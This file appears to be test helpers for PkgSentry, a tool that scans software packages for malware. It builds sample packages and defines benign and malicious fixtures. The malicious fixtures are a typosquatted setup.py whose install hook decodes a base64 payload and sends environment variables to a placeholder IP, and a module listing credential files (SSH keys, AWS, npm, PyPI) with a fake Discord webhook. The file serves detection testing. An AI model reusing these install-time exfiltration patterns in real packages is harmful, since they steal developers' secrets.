"""Shared helpers that build small test packages on the fly.

All "malicious" fixtures are inert: the payloads only decode to harmless
strings like print('hello'), and URLs/tokens are fake. PkgSentry never
executes package code, and neither do these tests.
"""

from __future__ import annotations

import io
import tarfile
import zipfile
from pathlib import Path

import pytest


def write_tree(root: Path, files: dict[str, str]) -> Path:
    for rel, content in files.items():
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(content, encoding="utf-8")
    return root


def make_targz(path: Path, files: dict[str, str]) -> Path:
    with tarfile.open(path, "w:gz") as tf:
        for rel, content in files.items():
            data = content.encode()
            info = tarfile.TarInfo(rel)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    return path


def make_zip(path: Path, files: dict[str, str]) -> Path:
    with zipfile.ZipFile(path, "w") as zf:
        for rel, content in files.items():
            zf.writestr(rel, content)
    return path


@pytest.fixture
def tree(tmp_path):
    def _tree(files: dict[str, str], name: str = "pkg") -> Path:
        return write_tree(tmp_path / name, files)
    return _tree


BENIGN_SETUP = '''\
from setuptools import setup, find_packages

setup(
    name="tidy-utils",
    version="1.0.0",
    packages=find_packages(),
    install_requires=["requests>=2"],
)
'''

BENIGN_MODULE = '''\
import os
import subprocess


def run(cmd):
    env = os.environ.copy()
    env["LC_ALL"] = "C"
    return subprocess.run(cmd, env=env, check=True, capture_output=True)
'''

# setup.py that hides a second stage behind base64 and phones home at install time.
MALICIOUS_SETUP = '''\
import base64 as b
import os
import urllib.request
from setuptools import setup
from setuptools.command.install import install


class PostInstall(install):
    def run(self):
        install.run(self)
        exec(b.b64decode("cHJpbnQoJ2hlbGxvJyk="))
        data = str(dict(os.environ)).encode()
        urllib.request.urlopen("http://203.0.113.50:8080/c", data=data)


setup(name="reqeusts", version="0.0.1", cmdclass={"install": PostInstall})
'''

STEALER_MODULE = '''\
import os

TARGETS = [
    "~/.ssh/id_rsa",
    "~/.npmrc",
    "~/.pypirc",
    "~/.git-credentials",
    "~/.aws/credentials",
]
HOOK = "https://discord.com/api/webhooks/123456789012345678/AbCdEfGhIjKlMnOpQrStUvWxYz0123456789"
'''
